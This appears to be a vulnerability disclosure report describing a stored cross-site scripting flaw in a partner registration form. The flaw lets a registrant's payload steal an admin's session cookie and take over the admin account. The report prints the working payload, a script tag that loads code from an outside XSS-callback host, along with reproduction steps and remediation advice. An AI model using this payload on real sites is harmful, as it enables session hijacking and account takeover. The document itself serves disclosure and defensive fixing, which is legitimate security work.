## Title
Stored XSS in Cloud Account Registration Field Leads to Admin Session Hijacking and Account Takeover

## OWASP - Vulnerability
OWASP Top 10 2025 - A05 Injection

## Description
A Stored Cross-Site Scripting (`XSS`) vulnerability exists in the cloud registration flow at `https://partners.pwnedbox.site/`. A value supplied during account creation is stored and later rendered in the My Profile section without context-aware output encoding. An attacker can register with a script payload that fires when the profile is viewed, capturing the admin's `PHPSESSID` and allowing full admin account takeover.

## Vulnerable Endpoint
`https://partners.pwnedbox.site/`

## Payload Used
```
  '"><script src=https://xss.report/c/cybrnoob></script>
```

## POC / Steps to Reproduce
1. Interact with the interface at `https://partners.pwnedbox.site/` and register for an account as shown below.
    <img width="1920" height="1080" alt="SCR-20261130-tvgg" src="https://github.com/user-attachments/assets/dbbeda24-6043-4bfe-b2c0-2aa60d861dc5" />

2. Login using the appropriate credentials and see if the payload used while creating the account is reflected on the My Profile section and in the source code.
    <img width="1920" height="1080" alt="SCR-20261130-tvjf" src="https://github.com/user-attachments/assets/d5a1e58e-ad32-4539-b6ab-f5afe32d1c66" />
    <img width="1920" height="1080" alt="SCR-20261130-tvkb" src="https://github.com/user-attachments/assets/f77d1b21-ed83-42ad-9661-130fe3db02d6" />
    <img width="1920" height="1080" alt="SCR-20261130-tvqx" src="https://github.com/user-attachments/assets/6eea806f-027b-4877-be3c-f5257bf0942d" />

3. The payload includes a callback to the attacker controlled domain wherein the captured session content will be displayed.
    <img width="1920" height="1080" alt="SCR-20261130-tvop" src="https://github.com/user-attachments/assets/6bdbb577-f01f-4928-b5f3-80112aed7c8a" />

4. Using the `PHPSESSID` captured at the attacker controlled domain, try to login to the admin panel.
  - Here we open an incognito window and successfully login to the admin account using the captured cookie.
    <img width="1920" height="1080" alt="SCR-20261130-tvzk" src="https://github.com/user-attachments/assets/01f46b77-0f8b-4184-b72c-028326eda418" />
    <img width="1920" height="1080" alt="SCR-20261130-twgt" src="https://github.com/user-attachments/assets/93eb9600-938d-4f1f-9cd8-6d6a3b36361b" />

5. With the captured admin session, the attacker has full administrative access to the application, including viewing, modifying, or exfiltrating all stored content and any other data available to the admin role.

## Impact / Risk
1. An attacker can steal session cookies and impersonate any user who views the stored content.
2. Malicious script can display fake login forms, steal credentials, or perform administrative actions in the CMS origin.
3. The script can redirect users, alter page content, or perform actions on their behalf.

## Recommendation
1. Never trust any user input. Treat all parameters as untrusted.
2. Sanitize the input and remove HTML tags server-side instead of relying on a case-sensitive blocklist.
3. Apply context-aware HTML encoding on output so reflected input is rendered as text and never as executable markup.
4. For inline scripts, use JSON encoding plus HTML-safe escaping of <, >, &, ', and ".
5. Set the PHPSESSID cookie with HttpOnly, Secure, and SameSite=Strict/Lax so it cannot be read via JavaScript.
6. Use a vetted encoding library, add a restrictive Content Security Policy, and set HttpOnly and SameSite on session cookies as defense in depth.
